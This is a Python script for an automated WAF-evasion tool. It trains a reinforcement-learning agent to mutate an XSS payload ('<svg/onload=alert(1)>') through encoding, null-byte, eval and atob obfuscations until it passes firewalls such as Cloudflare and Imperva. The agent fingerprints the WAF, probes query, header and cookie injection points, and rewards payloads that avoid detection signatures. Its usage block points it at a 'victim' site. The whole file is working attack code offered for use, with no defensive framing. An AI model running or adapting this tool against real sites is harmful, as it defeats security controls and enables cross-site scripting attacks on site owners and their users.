# waf_bypass_ai.py - Reinforcement learning for WAF bypass
import numpy as np
import random
import json
import re
import requests
from collections import defaultdict
import tensorflow as tf
from tensorflow.keras import layers, models
from sklearn.preprocessing import LabelEncoder

class WAFBypassAgent:
    def __init__(self, target_url, waf_type='unknown'):
        self.target_url = target_url
        self.waf_type = waf_type
        self.state_size = 100  # Max payload length
        self.action_size = 50  # Number of mutation actions
        self.memory = []
        self.gamma = 0.95  # Discount factor
        self.epsilon = 1.0  # Exploration rate
        self.epsilon_min = 0.01
        self.epsilon_decay = 0.995
        self.learning_rate = 0.001
        self.model = self._build_model()
        self.target_model = self._build_model()
        
        # WAF detection patterns
        self.waf_patterns = {
            'cloudflare': [r'_cf', r'__cf', r'cf-'],
            'modsecurity': [r'ModSecurity', r'OWASP', r'rule'],
            'aws': [r'aws:cloudfront', r'x-amz'],
            'fortinet': [r'FortiWeb', r'FORTIWAF'],
            'akamai': [r'Akamai', r'akamaitech'],
            'imperva': [r'Imperva', r'incapsula']
        }
        
        self.actions = [
            'case_mutate',
            'space_insert',
            'comment_insert',
            'url_encode',
            'double_encode',
            'html_entity',
            'base64_encode',
            'unicode_escape',
            'hex_encode',
            'null_byte_insert',
            'line_break_insert',
            'tab_insert',
            'attribute_reorder',
            'tag_split',
            'event_substitute',
            'function_obfuscate',
            'string_concat',
            'eval_wrap',
            'atob_wrap',
            'character_substitution'
        ]
    
    def _build_model(self):
        model = models.Sequential([
            layers.Dense(256, input_dim=self.state_size, activation='relu'),
            layers.Dropout(0.2),
            layers.Dense(128, activation='relu'),
            layers.Dropout(0.2),
            layers.Dense(64, activation='relu'),
            layers.Dense(self.action_size, activation='linear')
        ])
        model.compile(optimizer='adam', loss='mse')
        return model
    
    def _payload_to_state(self, payload):
        """Convert payload to state vector"""
        # Pad or truncate to state_size
        encoded = [ord(c) % 256 for c in payload[:self.state_size]]
        if len(encoded) < self.state_size:
            encoded += [0] * (self.state_size - len(encoded))
        return np.array(encoded) / 255.0
    
    def _detect_waf(self, response):
        """Detect WAF type from response"""
        for waf, patterns in self.waf_patterns.items():
            for pattern in patterns:
                if re.search(pattern, response.text, re.I):
                    return waf
        return 'unknown'
    
    def _test_payload(self, payload):
        """Test if payload bypasses WAF"""
        try:
            # Test with various injection points
            test_points = [
                ('param', {'q': payload}),
                ('header', {'X-Test': payload}),
                ('cookie', {'test': payload})
            ]
            
            for point_type, data in test_points:
                if point_type == 'header':
                    response = requests.get(self.target_url, headers=data)
                elif point_type == 'cookie':
                    response = requests.get(self.target_url, cookies=data)
                else:
                    response = requests.get(self.target_url, params=data)
                
                # Check if WAF blocked
                if response.status_code in [403, 406, 429, 503]:
                    return False
                
                # Check for reflection
                if payload in response.text:
                    return True
            
            return False
        except:
            return False
    
    def _get_reward(self, payload, response):
        """Calculate reward for payload"""
        reward = 0
        
        # Success if payload executes
        if self._test_payload(payload):
            reward += 100
        
        # Additional rewards for:
        # - Bypassing WAF (detected type)
        if response.status_code == 200:
            reward += 10
        
        # - Short payloads (efficiency)
        if len(payload) < 100:
            reward += 5
        
        # - Multiple bypass techniques
        techniques = []
        if '%' in payload: techniques.append('encoding')
        if '&#' in payload: techniques.append('html_entity')
        if '/*' in payload: techniques.append('comment')
        if 'on' in payload and '=' in payload: techniques.append('event_handler')
        
        if len(techniques) >= 3:
            reward += 20
        
        # - Avoiding common signatures
        if not re.search(r'alert|eval|fetch|document\.cookie', payload):
            reward += 10
        
        return reward
    
    def remember(self, state, action, reward, next_state, done):
        self.memory.append((state, action, reward, next_state, done))
    
    def act(self, state):
        if np.random.rand() <= self.epsilon:
            return random.randrange(self.action_size)
        act_values = self.model.predict(state)
        return np.argmax(act_values[0])
    
    def replay(self, batch_size):
        if len(self.memory) < batch_size:
            return
        
        minibatch = random.sample(self.memory, batch_size)
        
        for state, action, reward, next_state, done in minibatch:
            target = reward
            if not done:
                target = (reward + self.gamma *
                         np.amax(self.target_model.predict(next_state)[0]))
            target_f = self.model.predict(state)
            target_f[0][action] = target
            self.model.fit(state, target_f, epochs=1, verbose=0)
        
        if self.epsilon > self.epsilon_min:
            self.epsilon *= self.epsilon_decay
    
    def mutate_payload(self, payload, action):
        """Apply mutation to payload"""
        if action == 'case_mutate':
            return self._case_mutate(payload)
        elif action == 'space_insert':
            return self._space_insert(payload)
        elif action == 'comment_insert':
            return self._comment_insert(payload)
        elif action == 'url_encode':
            return self._url_encode(payload)
        elif action == 'double_encode':
            return self._double_encode(payload)
        elif action == 'html_entity':
            return self._html_entity(payload)
        elif action == 'base64_encode':
            return self._base64_encode(payload)
        elif action == 'unicode_escape':
            return self._unicode_escape(payload)
        elif action == 'hex_encode':
            return self._hex_encode(payload)
        elif action == 'null_byte_insert':
            return self._null_byte_insert(payload)
        elif action == 'line_break_insert':
            return self._line_break_insert(payload)
        elif action == 'tab_insert':
            return self._tab_insert(payload)
        elif action == 'attribute_reorder':
            return self._attribute_reorder(payload)
        elif action == 'tag_split':
            return self._tag_split(payload)
        elif action == 'event_substitute':
            return self._event_substitute(payload)
        elif action == 'function_obfuscate':
            return self._function_obfuscate(payload)
        elif action == 'string_concat':
            return self._string_concat(payload)
        elif action == 'eval_wrap':
            return self._eval_wrap(payload)
        elif action == 'atob_wrap':
            return self._atob_wrap(payload)
        elif action == 'character_substitution':
            return self._character_substitution(payload)
        else:
            return payload
    
    def _case_mutate(self, payload):
        result = []
        for c in payload:
            if c.isalpha() and random.random() < 0.3:
                result.append(c.upper() if random.random() < 0.5 else c.lower())
            else:
                result.append(c)
        return ''.join(result)
    
    def _space_insert(self, payload):
        parts = []
        for c in payload:
            parts.append(c)
            if random.random() < 0.1 and c in '<>=':
                parts.append(' ' * random.randint(1, 5))
        return ''.join(parts)
    
    def _comment_insert(self, payload):
        if '<' in payload and '>' in payload:
            parts = payload.split('>')
            if len(parts) >= 2:
                parts[0] = parts[0] + '<!--' + 'x' * random.randint(1, 5) + '-->'
                return '>'.join(parts)
        return payload
    
    def _url_encode(self, payload):
        return ''.join(f'%{ord(c):02X}' if random.random() < 0.5 else c for c in payload)
    
    def _double_encode(self, payload):
        first = self._url_encode(payload)
        return self._url_encode(first)
    
    def _html_entity(self, payload):
        chars = []
        for c in payload:
            if random.random() < 0.3 and c in '<>="\'&':
                chars.append(f'&#x{ord(c):X};')
            else:
                chars.append(c)
        return ''.join(chars)
    
    def _base64_encode(self, payload):
        import base64
        return base64.b64encode(payload.encode()).decode()
    
    def _unicode_escape(self, payload):
        return ''.join(f'\\u{ord(c):04X}' if random.random() < 0.3 else c for c in payload)
    
    def _hex_encode(self, payload):
        return ''.join(f'\\x{ord(c):02X}' if random.random() < 0.3 else c for c in payload)
    
    def _null_byte_insert(self, payload):
        parts = []
        for c in payload:
            parts.append(c)
            if random.random() < 0.1:
                parts.append('\x00')
        return ''.join(parts)
    
    def _line_break_insert(self, payload):
        parts = []
        for c in payload:
            parts.append(c)
            if random.random() < 0.1:
                parts.append('\n')
        return ''.join(parts)
    
    def _tab_insert(self, payload):
        parts = []
        for c in payload:
            parts.append(c)
            if random.random() < 0.1:
                parts.append('\t')
        return ''.join(parts)
    
    def _attribute_reorder(self, payload):
        attrs = re.findall(r'(\w+)=["\']([^"\']*)["\']', payload)
        if len(attrs) > 1:
            random.shuffle(attrs)
            tag = payload.split()[0] if payload.startswith('<') else '<'
            new_payload = f'<{tag}'
            for name, value in attrs:
                new_payload += f' {name}="{value}"'
            new_payload += '>'
            return new_payload
        return payload
    
    def _tag_split(self, payload):
        return re.sub(r'<(\w+)', r'<\1\r\n', payload)
    
    def _event_substitute(self, payload):
        events = {
            'onload': ['onload', 'onerror', 'onclick', 'onmouseover', 'onfocus'],
            'alert': ['alert', 'confirm', 'prompt', 'eval', 'fetch']
        }
        
        for original, replacements in events.items():
            if original in payload:
                payload = payload.replace(original, random.choice(replacements))
        
        return payload
    
    def _function_obfuscate(self, payload):
        # Convert function calls to obfuscated versions
        funcs = re.findall(r'(\w+)\s*\(', payload)
        for func in funcs:
            if func in ['alert', 'eval', 'fetch', 'document']:
                obfuscated = ''.join(random.choice('abcdefghijklmnopqrstuvwxyz') for _ in range(8))
                payload = payload.replace(func, obfuscated)
        return payload
    
    def _string_concat(self, payload):
        # Split strings with concatenation
        strings = re.findall(r'["\']([^"\']*)["\']', payload)
        for s in strings:
            if len(s) > 3:
                split_point = random.randint(1, len(s)-2)
                new_s = f'"{s[:split_point]}" + "{s[split_point:]}"'
                payload = payload.replace(f'"{s}"', new_s)
        return payload
    
    def _eval_wrap(self, payload):
        return f'eval("{payload}")'
    
    def _atob_wrap(self, payload):
        import base64
        encoded = base64.b64encode(payload.encode()).decode()
        return f'atob("{encoded}")'
    
    def _character_substitution(self, payload):
        substitutes = {
            '<': ['&lt;', '&#x3C;', '%3C', '\\u003C'],
            '>': ['&gt;', '&#x3E;', '%3E', '\\u003E'],
            '"': ['&quot;', '&#x22;', '%22', "'"],
            "'": ['&#x27;', '%27', '"'],
            '=': ['&#x3D;', '%3D'],
            '/': ['&#x2F;', '%2F']
        }
        
        for char, repl in substitutes.items():
            if char in payload and random.random() < 0.3:
                payload = payload.replace(char, random.choice(repl))
        
        return payload
    
    def train(self, payload, iterations=1000):
        """Train the agent to generate bypass payloads"""
        print(f'[AI] Training WAF bypass agent on: {payload[:50]}...')
        
        state = self._payload_to_state(payload)
        best_payload = payload
        best_reward = 0
        
        for episode in range(iterations):
            # Choose action
            action = self.act(state)
            
            # Apply mutation
            mutated = self.mutate_payload(payload, action)
            
            # Test payload
            try:
                response = requests.get(self.target_url, params={'q': mutated})
                reward = self._get_reward(mutated, response)
                
                # Update best
                if reward > best_reward:
                    best_payload = mutated
                    best_reward = reward
                    print(f'[AI] New best payload: {mutated[:50]}... (reward: {reward})')
                    with open('best_payload.txt', 'w') as f:
                        f.write(mutated)
                
                # Store experience
                next_state = self._payload_to_state(mutated)
                done = reward >= 100  # Success
                self.remember(state, action, reward, next_state, done)
                
                # Replay
                self.replay(32)
                
                # Update state
                state = next_state
                
                if done:
                    print(f'[AI] Found working payload!')
                    break
                    
            except Exception as e:
                print(f'[AI] Error: {e}')
        
        return best_payload

# Usage
agent = WAFBypassAgent(
    target_url='https://victim.com/search',
    waf_type='cloudflare'
)

# Start with known payload
seed_payload = '<svg/onload=alert(1)>'
bypass_payload = agent.train(seed_payload, iterations=500)
print(f'[AI] Final payload: {bypass_payload}')
